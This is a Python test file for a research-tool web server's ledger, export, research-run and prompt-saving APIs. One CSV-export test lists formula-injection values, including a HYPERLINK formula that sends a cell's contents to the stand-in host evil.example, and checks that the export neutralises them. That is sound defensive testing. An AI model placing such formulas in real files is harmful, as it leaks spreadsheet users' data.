        write_json(call / "request.json", dict(sent, backend="claude", tools=["Read"]))
        write(call / "prompt.txt", "the exact prompt")
        write_json(call / "launch.json", {"command": ["claude"], "cwd": str(folder / "work")})
        write(call / "stdout.jsonl", lines({"type": "system", "subtype": "init", "model": "m1"}))
        return folder

    def processes(self, alive):
        """The process table the server sees: the terminal's run.py research, while `alive`."""
        command = "/usr/bin/python3 -B run.py research --config w.yaml"
        table = {}
        if alive:
            table[424242] = {"ppid": 1, "pgid": 424242, "started": "x", "command": command}
        self.swap(jobs, "process_table", lambda fresh=False: table)

    def test_the_ledger_lists_the_researchers_call_with_the_research_running_or_not(self):
        folder = self.research_in_a_terminal()
        identifier = "r:2026-10-06_20-15-00/call-001"

        def row():
            calls = self.get("/api/ledger", config=str(self.shown))[1]["calls"]
            return next(call for call in calls if call["id"] == identifier)

        self.processes(alive=True)
        found = row()
        self.assertEqual(
            (found["kind"], found["harness"], found["sub"], found["run_id"], found["status"]),
            ("researcher", "(research)", "call-001", None, "running"),
        )
        # The call page: the exact prompt, and what a researcher call is.
        status, detail = self.get("/api/call", config=str(self.shown), id=identifier)
        self.assertEqual(status, 200, detail)
        self.assertEqual(detail["prompt"], "the exact prompt")
        self.assertTrue(any("Start research" in text for text in detail["about"]), detail["about"])
        # Its run.py research is gone and wrote no result: the call was cut short.
        self.processes(alive=False)
        self.assertEqual(row()["status"], "interrupted")
        # Ended (result.json): not running, whatever the process table says.
        self.processes(alive=True)
        write_json(folder / "result.json", {"status": "paused", "reason": "stopped", "files": []})
        self.assertEqual(row()["status"], "interrupted")

    def test_the_dialog_warns_of_another_research_or_a_search_on_the_papers_folder(self):
        info = self.get("/api/research", config=str(self.shown))[1]
        self.assertEqual((info["running"], info["searches"]), (None, []))
        # A research on this papers folder started in a terminal, still running.
        folder = self.research_in_a_terminal()
        self.processes(alive=True)
        info = self.get("/api/research", config=str(self.shown))[1]
        self.assertEqual(
            info["running"],
            {"dir": str(folder), "pid": 424242, "started": "2026-10-06T20:15:00+00:00"},
        )
        self.processes(alive=False)  # Its process is gone: nothing runs.
        self.assertIsNone(self.get("/api/research", config=str(self.shown))[1]["running"])
        # A search of another workflow file whose proposer uses the same papers folder.
        other = write(
            self.root / "other" / "workflow.yaml",
            WORKFLOW + "proposer: {papers_dir: ../shown/x/../papers}\n",
        )
        command = f"/usr/bin/python3.11 -B run.py search --config {other}"
        self.searches.append(
            {"pid": 999402, "started": "x", "command": command, "config": str(other), "cwd": None}
        )
        self.assertEqual(self.get("/api/research", config=str(self.shown))[1]["searches"], [str(other)])  # fmt: skip
        # Warnings only: the research starts all the same.
        started = self.record_starts()
        self.assertEqual(self.start(task="t", keep_top=3)[0], 200)
        self.assertEqual(len(started), 1)

    @needs_runner
    def test_the_research_placeholders_are_the_ones_run_py_fills_in(self):
        item = next(i for i in settings.PROMPT_FILES if i["path"] == "prompts/research.md")
        names = run.RESEARCH_PLACEHOLDERS.pattern.split("(", 1)[1].split(")", 1)[0].split("|")
        self.assertEqual(sorted(item["placeholders"]), sorted("{" + name + "}" for name in names))


@needs_runner
class ResearchRunTests(ServerCase):
    """Start research end to end: the page's own request starts the real run.py research, with the
    stand-in Claude Code of tests/ as the researcher (no model is called) and MH_TRASH_DIR as the
    Trash (nothing goes to the real one); its records and its job say how it ended."""

    def setUp(self):
        super().setUp()
        trash = mock.patch.dict(os.environ, {"MH_TRASH_DIR": str(self.root / "trash")})
        trash.start()
        self.addCleanup(trash.stop)

    def workflow(self, mode):
        fake = [sys.executable, "-B", str(ROOT / "tests" / "fake_claude.py"), f"--fake-mode={mode}"]
        judge = [sys.executable, "-B", str(ROOT / "tests" / "fake_codex_judge.py")]
        values = settings.field_defaults()
        values["benchmark"].update(path="jobs")
        values["search"].update(iterations=1, run_dir="runs/run", seed_harness="", sandbox=False)
        values["storage"].update(memory_dir="memory", answers_dir="answers")
        values["proposer"].update(
            backend="claude", command=fake, model="claude-opus-5-5", effort="low",
            papers_dir="papers", web_search="live", network=True, timeout_seconds=60,
        )  # fmt: skip
        values["proposer"].pop("windows_sandbox")  # A Codex setting: run.py refuses it for Claude.
        values["target"].update(command=[sys.executable], model="fake", timeout_seconds=60)
        values["target2"]["model"] = ""
        values["judge"].update(command=judge, model="fake-judge", timeout_seconds=60)
        write(self.root / "papers" / ".gitkeep", "")
        write(self.root / "papers" / "INDEX.md", "# An old library\n")
        return write(self.root / "workflow.yaml", settings.emit_workflow_yaml(values))

    def finished(self, job_id, seconds=120):
        deadline = time.time() + seconds
        while time.time() < deadline:
            job = self.app.jobs.get(job_id)
            if job["status"] not in ("running", "stopping"):
                return job
            time.sleep(0.2)
        self.fail(f"the job did not end within {seconds} s")

    def log(self, job):
        return self.get("/api/job/log", id=job["id"])[1]["text"]

    def test_a_research_collects_papers_and_its_card_says_so(self):
        path = self.workflow("ok")
        status, job = self.post("/api/job/start", kind="research", config=str(path), task="T", keep_top=2)  # fmt: skip
        self.assertEqual(status, 200, job)
        ended = self.finished(job["id"])
        self.assertEqual((ended["status"], ended["exit_code"]), ("finished", 0), self.log(job))
        self.assertIn("Research complete:", self.log(job))
        research = self.get("/api/state", config=str(path))[1]["research"]
        record = research["record"]
        self.assertTrue(research["own"])
        self.assertEqual((record["status"], record["task"], record["keep_top"]), ("complete", "T", 2))
        self.assertEqual(record["files"], ["doe-2026-fake-paper.pdf", "index.md"])
        self.assertEqual(record["final_message"], "Fake research complete")
        self.assertEqual(research["index"], str(self.root / "papers" / "index.md"))
        # The old library went to the stand-in Trash, the .gitkeep stayed.
        moved = self.root / "trash" / os.path.basename(record["dir"])
        self.assertTrue((moved / "INDEX.md").is_file())
        self.assertTrue((self.root / "papers" / ".gitkeep").is_file())
        # The ledger lists the researcher's call, finished.
        calls = self.get("/api/ledger", config=str(path))[1]["calls"]
        (call,) = [row for row in calls if row["kind"] == "researcher"]
        self.assertEqual((call["id"], call["status"]), (record["call"], "ok"))

    def test_pause_ends_the_session_and_the_record_says_paused(self):
        path = self.workflow("slow")
        status, job = self.post("/api/job/start", kind="research", config=str(path))
        self.assertEqual(status, 200, job)
        streams = self.root / "runs" / "research"
        deadline = time.time() + 60
        while time.time() < deadline:
            found = list(streams.glob("*/call-001/stdout.jsonl"))
            if found and found[0].stat().st_size > 0:
                break
            time.sleep(0.1)
        self.assertEqual(self.post("/api/job/stop", id=job["id"])[0], 200)  # One interrupt.
        ended = self.finished(job["id"])
        self.assertEqual((ended["status"], ended["exit_code"]), ("stopped", 0), self.log(job))
        record = self.get("/api/state", config=str(path))[1]["research"]["record"]
        self.assertEqual(record["status"], "paused")
        self.assertIn("you stopped the run", record["reason"])


class LedgerApiTests(ServerCase):
    """The ledger, the token totals, one call in full and the export, over HTTP. The record helpers
    come from test_ledger.py (run the suite with `discover -s ui/tests`)."""

    def run_with_calls(self):
        """A run on disk (id r1) with a proposer call, two base models' calls and a judge call."""
        from test_ledger import (
            CLAUDE,
            CODEX,
            JUDGE,
            PROPOSER,
            claude_call,
            claude_events,
            codex_call,
            codex_events,
            episode,
            profile,
            verdict,
        )

        path, memory = self.run_on_disk()
        run_dir = self.root / "run"
        config = {"target": CODEX, "target2": CLAUDE, "proposer": PROPOSER, "judge": JUDGE}
        write_json(run_dir / "run.json", {"id": "r1", "identity": {"config": config}})
        harness = memory / "harness1"
        codex_call(harness / "proposal-001", codex_events(), role="proposer", model=PROPOSER)
        evaluation = harness / "problem_p1" / "evaluation_harness1_challenger"
        write_json(evaluation / "evaluation.json", {"comparison": "harness1", "role": "challenger", "problem_id": "p1"})  # fmt: skip
        solver = episode(evaluation / "solver-001", {"status": "ok", "calls": 2})
        codex_call(solver / "call-001", codex_events())
        claude_call(solver / "call-002", claude_events())
        judge = (
            run_dir
            / "judge"
            / "harness1"
            / "problem_p1"
            / "evaluation_harness1_challenger"
            / "judge-001"
        )
        codex_call(judge / "attempt-1", codex_events(), role="judge", model=JUDGE,
                   access=profile("mh_judge", "/s", mode="read"))  # fmt: skip
        write_json(judge / "result.json", verdict("PASS_WITH_FIX"))
        return path, memory

    def test_a_call_cut_off_with_run_py_shows_the_usage_its_stream_holds(self):
        """run.py itself was killed: no folder says the calls ended, so only the server knows they did."""
        path, memory = self.run_on_disk()
        self.student_call(memory, "finished", [*REQUEST_ONLY, RESULT])
        self.student_call(memory, "cut-short", REQUEST_ONLY)
        status, book = self.get("/api/ledger", config=path)
        self.assertEqual(status, 200)
        rows = {call["problem"]: call for call in book["calls"]}
        done, cut = rows["finished"], rows["cut-short"]
        self.assertEqual((done["status"], cut["status"]), ("interrupted", "interrupted"))
        self.assertEqual((done["usage"]["input"], done["usage"]["output"]), (5000, 800))
        # Read from the stream, as runtime.usage_of reads a call without usage.json: partial.
        self.assertEqual(
            (done["tokens"]["weighted"], done["usage_partial"], done["usage_lower_bound"]),
            # run.py's defaults for a Claude model it has no rates of: 1 : 0.05 : 1.25 : 5.
            (500 + 4000 * 0.05 + 500 * 1.25 + 800 * 5, True, False),
        )
        self.assertEqual((cut["usage"]["input"], cut["usage"]["output"]), (30, 70))
        self.assertEqual((cut["usage_partial"], cut["usage_lower_bound"]), (True, True))
        # No weights recorded with the call and no base model on its model: run.py's Claude
        # defaults.
        self.assertEqual(cut["weights_source"], "default")
        self.assertAlmostEqual(cut["tokens"]["weighted"], 30 + 70 * 5)
        student = self.get("/api/usage", config=path)[1]["totals"]["roles"]["student"]
        self.assertEqual(
            (student["calls"], student["running"], student["input"], student["output"]),
            (2, 0, 5030, 870),
        )
        self.assertEqual(
            (student["unreported"], student["partial"], student["lower_bound"]), (0, 2, 1)
        )
        self.assertAlmostEqual(student["weighted"], 5325 + 380)

    def test_the_ledger_lists_every_role_with_the_weights_it_applied(self):
        path, _ = self.run_with_calls()
        status, book = self.get("/api/ledger", config=path)
        self.assertEqual((status, book["current_run"], book["live"]), (200, "r1", False))
        self.assertNotIn("prices", book)  # The UI's own price overrides are gone.
        self.assertEqual(
            [(s["student"], s["model"], s["weights"]["cached_input"]) for s in book["students"]],
            [(1, "gpt-6-astra", 0.1), (2, "claude-fable-5-1", 0.025)],
        )
        self.assertEqual(book["default_weights"]["claude"]["cached_input"], 0.05)
        rows = {call["id"]: call for call in book["calls"]}
        judge = rows["m:harness1/problem_p1/evaluation_harness1_challenger/judge-001/attempt-1"]
        # The workflow file names no base model: the run's saved base models and the calls' own
        # weights.
        self.assertEqual(
            (judge["kind"], judge["verdict"], judge["weights_source"]),
            ("judge", "PASS_WITH_FIX", "run"),
        )
        students = sorted(
            (c["student"], c["weights_source"]) for c in rows.values() if c["kind"] == "student"
        )
        self.assertEqual(students, [(1, "call"), (2, "call")])
        self.assertEqual(rows["m:harness1/proposal-001"]["weights_source"], "run")
        # The workflow file sets other token weights now: every call, the earlier ones too, is
        # weighed with them (they are soft: a run may change them between rounds).
        write(
            path,
            path.read_text()
            + "target:\n  model: gpt-6-astra\n  price_input: 2\n  price_cached_input: 0.1\n  price_cache_write: 2.5\n  price_output: 10\n",
        )
        rows = {call["id"]: call for call in self.get("/api/ledger", config=path)[1]["calls"]}
        changed = rows["m:harness1/problem_p1/evaluation_harness1_challenger/judge-001/attempt-1"]
        self.assertEqual(
            (changed["weights_source"], changed["weights"]["cached_input"]), ("workflow", 0.05)
        )
        self.assertLess(changed["tokens"]["weighted"], judge["tokens"]["weighted"])
        first = rows["m:harness1/problem_p1/evaluation_harness1_challenger/solver-001/call-001"]
        self.assertEqual((first["weights_source"], first["student"]), ("workflow", 1))
        self.assertEqual(self.post("/api/prices", prices={})[0], 404)

    def test_usage_has_totals_by_role_and_by_model(self):
        from test_ledger import CLAUDE_WEIGHTED, CODEX_WEIGHTED

        path, memory = self.run_with_calls()
        write_json(memory / "harness9" / "origin.json", {"run_id": "another-run", "iteration": 1})
        # A call of another run that shares the memory folder is not this run's.
        self.student_call(memory, "p9", [RESULT], ended=True, usage=[RESULT])
        (memory / "harness1" / "problem_p9").rename(memory / "harness9" / "problem_p9")
        evaluation = memory / "harness9" / "problem_p9" / "evaluation_harness1_challenger"
        write_json(evaluation / "evaluation.json", {"comparison": "harness9", "problem_id": "p9"})
        status, found = self.get("/api/usage", config=path)
        self.assertEqual((status, found["run_id"]), (200, "r1"))
        spend = found["totals"]
        roles, models, total = spend["roles"], spend["models"], spend["total"]
        self.assertEqual(
            {kind: entry["calls"] for kind, entry in roles.items()},
            {"proposer": 1, "student": 2, "judge": 1},
        )
        self.assertAlmostEqual(roles["student"]["weighted"], CODEX_WEIGHTED + CLAUDE_WEIGHTED)
        self.assertEqual(sorted(models), ["claude-fable-5-1", "gpt-6-astra"])
        self.assertEqual(models["gpt-6-astra"]["roles"], {"proposer": 1, "student": 1, "judge": 1})
        self.assertEqual(
            (models["claude-fable-5-1"]["student"], models["claude-fable-5-1"]["backend"]),
            (2, "claude"),
        )
        self.assertEqual((total["calls"], total["unreported"], total["running"]), (4, 0, 0))
        self.assertAlmostEqual(total["weighted"], 3 * CODEX_WEIGHTED + CLAUDE_WEIGHTED)
        self.assertEqual([s["slot"] for s in found["students"]], ["target", "target2"])
        for entry in (total, *roles.values(), *models.values()):
            self.assertTrue(set(ledger.usage_entry()) <= set(entry))
        self.assertEqual(sorted(spend["problems"]), ["p1"])  # The other run's p9 is not this run's.

    def test_a_running_call_is_not_counted_as_unreported(self):
        path, memory = self.run_on_disk()
        self.student_call(memory, "p1", REQUEST_ONLY)
        self.swap(self.app, "live", lambda context, outside=None: True)
        student = self.get("/api/usage", config=path)[1]["totals"]["roles"]["student"]
        self.assertEqual((student["calls"], student["running"], student["unreported"]), (1, 1, 0))
        # In flight: its stream's own requests reported 30 tokens in and 70 out so far.
        self.assertEqual((student["in_flight"]["calls"], student["in_flight"]["reported"]), (1, 1))
        self.assertGreaterEqual(student["in_flight"]["total"], 100)

    def test_one_call_in_full(self):
        path, _ = self.run_with_calls()
        identifier = "m:harness1/problem_p1/evaluation_harness1_challenger/judge-001/attempt-1"
        status, detail = self.get("/api/call", config=path, id=identifier)
        self.assertEqual((status, detail["record"]["id"]), (200, identifier))
        self.assertEqual(detail["judge"]["category"], "PASS_WITH_FIX")
        self.assertEqual(detail["access"]["summary"][2:], ["Writes: nothing.", "Network: off."])
        self.assertEqual((detail["prompt"], detail["response"]), ("prove it", "done"))
        timeline = self.get("/api/call/timeline", config=path, id=identifier)[1]
        self.assertEqual(timeline["total"], len(timeline["entries"]))
        self.assertIn(
            "thread", self.get("/api/call/line", config=path, id=identifier, line=1)[1]["text"]
        )
        self.assertEqual(self.get("/api/call", config=path, id="m:nothing")[0], 404)
        # The explanations that hold for every call of the kind come apart from the notes about this
        # one.
        self.assertIn("critic", " ".join(detail["about"]))
        self.assertEqual((detail["goal"], detail["record"]["goal"]), (None, False))

    def test_a_goal_session_in_full(self):
        path, memory = self.run_on_disk()
        folder = memory / "harness1" / "problem_p1" / "evaluation_harness1_challenger"
        call = folder / "solver-001" / "call-001"
        usage = {"input_tokens": 90, "output_tokens": 10}
        events = [
            {"type": "thread.started", "thread_id": "thr-1"},
            {"type": "turn.started", "turn_id": "t1", "trigger": "explicit"},
            {"type": "goal.updated", "status": "active", "tokens_used": 0},
            {"type": "usage.updated", "thread_id": "thr-1", "usage": usage},
            {"type": "turn.completed", "turn_id": "t1", "usage": usage},
        ]
        write(call / "prompt.txt", "Solve it")
        write(call / "response.txt", "The solution.")
        write(call / "stdout.jsonl", "".join(json.dumps(event) + "\n" for event in events))
        write_json(call / "process.json", {"elapsed_seconds": 3.0, "exit_code": 0})
        write_json(call / "usage.json", [{"input_tokens": 90, "output_tokens": 10}])
        request = {
            "model": {"model": "gpt-6-astra", "effort": "max"},
            "role": "student",
            "backend": "codex",
            "transport": "app-server",
            "goal": {"objective": "Solve it", "mode": True},
        }
        write_json(call / "request.json", request)
        write_json(
            call / "goal.json",
            {"thread_id": "thr-1", "objective": "Solve it", "status": "complete"},
        )
        identifier = "m:harness1/problem_p1/evaluation_harness1_challenger/solver-001/call-001"
        status, detail = self.get("/api/call", config=path, id=identifier)
        self.assertEqual(status, 200, detail)
        self.assertEqual((detail["record"]["goal"], detail["record"]["thread_id"]), (True, "thr-1"))
        self.assertEqual(
            (detail["goal"]["thread_id"], detail["goal"]["status"]), ("thr-1", "complete")
        )
        self.assertEqual([turn["trigger"] for turn in detail["goal"]["turns"]], ["explicit"])
        self.assertEqual(detail["goal"]["usage"]["input"], 90)
        self.assertTrue(any("ran as a Codex goal" in text for text in detail["about"]))
        self.assertEqual((detail["response"], detail["prompt"]), ("The solution.", "Solve it"))
        titles = [
            e["title"]
            for e in self.get("/api/call/timeline", config=path, id=identifier)[1]["entries"]
        ]
        self.assertIn("Turn 1 started (started by the meta-harness)", titles)
        listing = self.get("/api/ledger", config=path)[1]["calls"]
        self.assertTrue([row for row in listing if row["id"] == identifier and row["goal"]])

    def test_csv_cells_cannot_be_read_as_formulas(self):
        path, memory = self.run_on_disk()
        hostile = [
            '=HYPERLINK("https://evil.example/?"&B2,"x")',
            "@SUM(1+1)",
            "+1+1",
            "-2+3",
            "\t=1+1",
            "plain",
        ]
        for problem in hostile:
            self.student_call(memory, problem, [RESULT], ended=True, usage=[RESULT])
        status, export = self.post("/api/export", config=str(path), format="csv")
        self.assertEqual((status, export["calls"]), (200, len(hostile)))
        with open(export["path"], encoding="utf-8", newline="") as stream:
            rows = list(csv.DictReader(stream))
        self.assertEqual(
            sorted(row["problem"] for row in rows),
            sorted("'" + p if p != "plain" else p for p in hostile),
        )
        for row in rows:
            for value in row.values():
                self.assertNotIn(value[:1], ("=", "+", "-", "@", "\t", "\r"), value)
            self.assertEqual(
                (row["input"], row["fresh_input"], row["usage_partial"], row["weighted"]),
                ("5000", "500", "False", "5325.0"),
            )
            self.assertEqual((row["weight_output"], row["weights_source"]), ("5.0", "default"))
        self.assertEqual(list(rows[0]), list(ledger.EXPORT_COLUMNS))
        self.assertEqual(server.csv_cell(-5), -5)
        self.assertEqual(server.csv_cell("\r=1"), "'\r=1")

    def test_export_with_content_holds_what_tools_returned_to_the_model(self):
        path, memory = self.run_on_disk()
        # Far longer than a timeline entry shows.
        returned = "line of a file the base model read\n" * 1000
        events = [
            {"type": "assistant", "message": {"content": [
                {"type": "tool_use", "id": "u1", "name": "Read", "input": {"file_path": "notes.md"}}]}},
            {"type": "user", "message": {"content": [
                {"type": "tool_result", "tool_use_id": "u1", "content": [{"type": "text", "text": returned}]}]}},
            RESULT,
        ]  # fmt: skip
        self.student_call(memory, "p1", events, ended=True, usage=[RESULT])
        self.student_call(memory, "p2", REQUEST_ONLY)
        status, export = self.post("/api/export", config=str(path), format="jsonl", content=True)
        self.assertEqual(status, 200)
        rows = {}
        for line in Path(export["path"]).read_text(encoding="utf-8").splitlines():
            row = json.loads(line)
            rows[row["problem"]] = row
        results = rows["p1"]["sent"]["tool_results"]
        self.assertEqual([(item["line"], item["tool"]) for item in results], [(2, "Read")])
        self.assertEqual(results[0]["text"], returned)
        self.assertEqual(rows["p1"]["sent"]["prompt"], "prove it")
        self.assertEqual(rows["p1"]["received"], "QED")
        self.assertEqual((rows["p1"]["usage_partial"], rows["p2"]["usage_partial"]), (False, True))
        self.assertEqual(
            (rows["p2"]["usage_lower_bound"], rows["p2"]["status"]), (True, "interrupted")
        )
        self.assertEqual(rows["p2"]["sent"]["tool_results"], [])

    def test_one_damaged_folder_does_not_stop_the_export(self):
        path, _ = self.run_with_calls()
        real = ledger.call_detail

        def detail(call):
            if call["kind"] == "proposer":
                raise ValueError("a damaged folder")
            return real(call)

        self.swap(ledger, "call_detail", detail)
        status, export = self.post(
            "/api/export",
            config=str(path),
            format="jsonl",
            ids=["m:harness1/proposal-001", ["not an id"]],
        )
        self.assertEqual((status, export["calls"]), (200, 1))
        row = json.loads(Path(export["path"]).read_text(encoding="utf-8"))
        self.assertIn("a damaged folder", row["content_error"])
        self.assertEqual((row["input"], row["weights_source"]), (79144, "run"))
        status, export = self.post("/api/export", config=str(path), format="jsonl", content=True)
        self.assertEqual((status, export["calls"]), (200, 4))
        rows = [
            json.loads(line)
            for line in Path(export["path"]).read_text(encoding="utf-8").splitlines()
        ]
        self.assertEqual(sum("sent" in row for row in rows), 3)

    def test_a_broken_character_does_not_break_the_export(self):
        self.assertEqual(json.loads(server.json_line({"text": "π ok"})), {"text": "π ok"})
        self.assertIn("π".encode(), server.json_line({"text": "π ok"}))
        broken = {"text": "half a pair \ud83d"}
        self.assertEqual(json.loads(server.json_line(broken)), broken)


class PromptTests(ServerCase):
    """compat-robustness#1: saving a prompt file, on every supported Python, and what Restore can do."""

    copy_repository = True

    def test_a_prompt_is_saved_exactly_as_typed(self):
        text = "Design a harness.\r\nSecond line with π.\n"
        status, answer = self.post("/api/prompt/save", path="prompts/proposer.md", text=text)
        self.assertEqual(status, 200, answer)
        self.assertEqual((self.repo / "prompts" / "proposer.md").read_bytes(), text.encode("utf-8"))
        listed = {item["path"]: item for item in answer["prompts"]}
        self.assertEqual(listed["prompts/proposer.md"]["text"], text)
        self.assertEqual(list((self.repo / "prompts").glob(".*.tmp")), [])
        # Each file says whether a change keeps a started run from continuing: the research files
        # are read by Start research only, the proposer's prompts may change between rounds, the
        # judge's files are part of a run's identity (run.py's own lists: SOFT_SOURCES and
        # judge_file). This copy is no git checkout.
        self.assertEqual(
            [(item["path"], item["identity"], item["blocks_resume"]) for item in answer["prompts"]],
            [
                ("prompts/research.md", "research", False),
                ("prompts/research_task.md", "research", False),
                ("prompts/proposer.md", "proposer", False),
                ("prompts/proposer_research.md", "proposer", False),
                ("judge/prompts/critic.md", "judge", True),
                ("judge/prompts/critic_input.md", "judge", True),
            ],
        )
        self.assertIn("between the rounds", listed["prompts/proposer.md"]["identity_text"])
        self.assertIn("judge_sha256", listed["judge/prompts/critic_input.md"]["identity_text"])
        self.assertIn("no search reads it", listed["prompts/research.md"]["identity_text"])
        if run:
            for item in answer["prompts"]:
                soft = item["path"] in run.SOFT_SOURCES
                hashed = item["path"].startswith("judge/") and run.judge_file(item["path"][6:])
                if item["identity"] == "research":  # Not part of a search run at all.
                    self.assertEqual((item["blocks_resume"], soft, hashed), (False, False, False))
                    continue
                self.assertEqual((item["blocks_resume"], soft), (hashed, not hashed), item["path"])
        self.assertEqual(
            {(item["changed"], item["committed"]) for item in answer["prompts"]}, {(None, False)}
        )
        # A character UTF-8 cannot store is refused, and the file stays as it was.
        status, answer = self.post(
            "/api/prompt/save", path="prompts/proposer.md", text="half \ud83d"
        )
        self.assertEqual(status, 400)
        self.assertEqual((self.repo / "prompts" / "proposer.md").read_bytes(), text.encode("utf-8"))
        # Nothing is kept on the side: every judge attempt records the prompt it was sent.
        self.assertFalse((self.root / "state" / "prompts").exists())

    def test_the_judge_input_template_keeps_its_placeholders(self):
        relative = "judge/prompts/critic_input.md"
        before = (self.repo / relative).read_bytes()
        status, answer = self.post(
            "/api/prompt/save", path=relative, text="{instructions}\n{statement}\nNo proof here.\n"
        )
        self.assertEqual(status, 400)
        self.assertIn("Missing: {solution}", answer["error"])
        self.assertEqual((self.repo / relative).read_bytes(), before)
        self.assertEqual(self.post("/api/prompt/save", path=relative, text=" \n")[0], 400)
        text = "Read {instructions}.\n\nSTATEMENT:\n{statement}\n\nPROOF:\n{solution}\n"
        status, answer = self.post("/api/prompt/save", path=relative, text=text)
        listed = {item["path"]: item for item in answer["prompts"]}
        self.assertEqual((status, listed[relative]["text"]), (200, text))
        # The critic's instructions have no placeholders of their own.
        status, _ = self.post(
            "/api/prompt/save", path="judge/prompts/critic.md", text="Be strict.\n"
        )
        self.assertEqual(status, 200)
        for path in ("run.py", "judge/critic.py", "../prompts/proposer.md", None):
            self.assertEqual(self.post("/api/prompt/save", path=path, text="x")[0], 403, path)

    def test_the_research_prompt_without_a_placeholder_is_saved_and_only_warned_about(self):
        """The research prompt's placeholders are filled in by run.py research. One taken out is
        not filled in: the page warns about it (missing_placeholders), the save is not refused."""
        relative = "prompts/research.md"
        text = "Search for {task}; keep the top {keep_top} in {papers_dir}.\n"  # No {date}.
        status, answer = self.post("/api/prompt/save", path=relative, text=text)
        self.assertEqual(status, 200, answer)
        self.assertEqual((self.repo / relative).read_bytes(), text.encode("utf-8"))
        item = {entry["path"]: entry for entry in answer["prompts"]}[relative]
        self.assertEqual(item["placeholders"], ["{task}", "{keep_top}", "{papers_dir}", "{date}"])
        self.assertEqual((item.get("strict"), item["filled_by"]), (None, "run.py research"))
        self.assertEqual(settings.missing_placeholders(item, text), ["{date}"])
        # The dialog's default task is a file of its own, saved as typed; the proposer's research
        # instructions keep their own entry.
        for path in ("prompts/research_task.md", "prompts/proposer_research.md"):
            status, answer = self.post("/api/prompt/save", path=path, text="Proof search.\n")
            self.assertEqual(status, 200, (path, answer))
            self.assertEqual((self.repo / path).read_bytes(), b"Proof search.\n")

    def test_restore_needs_a_version_in_the_last_commit(self):
        answers = {
            ("status", "--porcelain", "--", "prompts/proposer.md"): (0, " M prompts/proposer.md\n"),
            ("cat-file", "-e", "HEAD:./prompts/proposer.md"): (0, ""),
            ("status", "--porcelain", "--", "prompts/research.md"): (0, ""),
            ("cat-file", "-e", "HEAD:./prompts/research.md"): (0, ""),
            ("status", "--porcelain", "--", "judge/prompts/critic.md"): (
                0,
                "?? judge/prompts/critic.md\n",
            ),
            ("cat-file", "-e", "HEAD:./judge/prompts/critic.md"): (128, ""),
        }  # judge/prompts/critic_input.md: git cannot run at all.
        self.swap(self.app, "_git", lambda *arguments: answers.get(arguments))
        listed = {item["path"]: item for item in self.get("/api/prompts")[1]["prompts"]}
        self.assertEqual(
            {path: (item["changed"], item["committed"]) for path, item in listed.items()},
            {
                "prompts/research.md": (False, True),
                "prompts/research_task.md": (None, False),  # No git answer, as for critic_input.md.
                "prompts/proposer.md": (True, True),
                "prompts/proposer_research.md": (None, False),  # Neither.
                "judge/prompts/critic.md": (None, False),
                "judge/prompts/critic_input.md": (None, False),
            },
        )
        ran = []
        real = subprocess.run

        def fake(argv, *args, **options):
            if argv[:2] != ["git", "checkout"]:
                return real(argv, *args, **options)
            ran.append(list(argv))
            return subprocess.CompletedProcess(argv, 0, stdout="", stderr="")

        self.swap(server.subprocess, "run", fake)
        status, answer = self.post("/api/prompt/restore", path="judge/prompts/critic.md")
        self.assertEqual(status, 400)
        self.assertIn("no committed version", answer["error"])
        self.assertEqual(ran, [])
        self.assertEqual(self.post("/api/prompt/restore", path="prompts/proposer.md")[0], 200)
        # The version of the last commit, not whatever the index holds.
        self.assertEqual(ran, [["git", "checkout", "HEAD", "--", "prompts/proposer.md"]])
        self.assertEqual(self.post("/api/prompt/restore", path="run.py")[0], 403)
        self.assertEqual(len(ran), 1)


class SettingsApiTests(ServerCase):
    """security#1 and compat-robustness#6: shipped files by identity, and paths resolved on the server."""

    def test_shipped_files_are_recognised_whatever_the_letter_case(self):
        template = ROOT / "workflows" / "WORKFLOW.yaml"
        if not template.exists():
            self.skipTest("this disk tells upper and lower case apart")
        before = template.read_bytes()
        context = self.get("/api/config", path=template)[1]
        self.assertTrue(context["template"])
        self.assertIn("read-only", context["read_only"])
        form = settings.to_form({})
        # `overwrite` stays false: even if a check failed, nothing could be written over the shipped file.
        status, answer = self.post("/api/config/save", path=str(template), form=form)
        self.assertEqual(status, 403, answer)
        self.assertEqual(template.read_bytes(), before)

    def test_the_settings_are_v2_and_the_judge_file_is_gone(self):
        boot = self.get("/api/bootstrap")[1]
        self.assertEqual(
            [group["section"] for group in boot["schema"]],
            ["benchmark", "search", "storage", "proposer", "target", "target2", "limits", "judge"],
        )
        self.assertEqual(boot["efforts"], ["low", "medium", "high", "xhigh", "max"])
        self.assertEqual(boot["student_defaults"]["claude"]["model"], "claude-opus-5-5")
        self.assertFalse([key for key in boot if key.startswith("judge_")])
        for method, endpoint in (("GET", "/api/judge-config"), ("POST", "/api/judge-config/save")):
            status, answer = self.request(method, endpoint, body={} if method == "POST" else None)
            self.assertEqual((status, answer["error"]), (404, "Unknown API endpoint."), endpoint)

    def test_a_path_is_resolved_like_run_py_resolves_it(self):
        seed = write(
            self.root / "project" / "seeds" / "mine" / "harness.py", "def solve(p, llm): ...\n"
        )
        workflow = write(self.root / "project" / "flows" / "w.yaml", WORKFLOW)
        status, listing = self.get("/api/fs", dir="../seeds/mine", relative_to=workflow)
        self.assertEqual((status, listing["dir"]), (200, str(seed.parent)))
        self.assertEqual([entry["name"] for entry in listing["entries"]], ["harness.py"])
        if os.name != "nt":  # What the path picker used to build after a visit to "/".
            doubled = "//" + str(seed.parent).lstrip("/")
            self.assertEqual(self.get("/api/fs", dir=doubled)[1]["dir"], str(seed.parent))
        # A folder that does not exist yet opens at the nearest one that does; "~" is the home folder.
        listing = self.get("/api/fs", dir="../runs/new/deeper", relative_to=workflow)[1]
        self.assertEqual(listing["dir"], str(self.root / "project"))
        home = self.root / "home"
        (home / "papers").mkdir(parents=True)
        with mock.patch.dict(os.environ, {"HOME": str(home), "USERPROFILE": str(home)}):
            listing = self.get("/api/fs", dir="~", relative_to=workflow)[1]
        self.assertEqual((listing["dir"], listing["entries"][0]["name"]), (str(home), "papers"))

    def test_a_copy_saved_elsewhere_points_at_the_same_places(self):
        source = self.root / "one" / "a.yaml"
        values = settings.field_defaults()
        values["benchmark"].update(path="jobs")
        values["search"].update(run_dir="../runs/tcs", seed_harness="seeds/mine")
        values["storage"].update(memory_dir="memory", answers_dir="/absolute/answers")
        values["proposer"].update(command=["./tools/codex", "exec"], papers_dir="papers")
        values["target2"]["command"] = ["bin/claude"]
        values["judge"]["command"] = ["tools/judge"]
        write(source, settings.emit_workflow_yaml(values))
        opened = write(self.root / "two" / "deep" / "opened.yaml", WORKFLOW)
        self.get(
            "/api/config", path=opened
        )  # A folder the UI may write to: a file in it was opened.
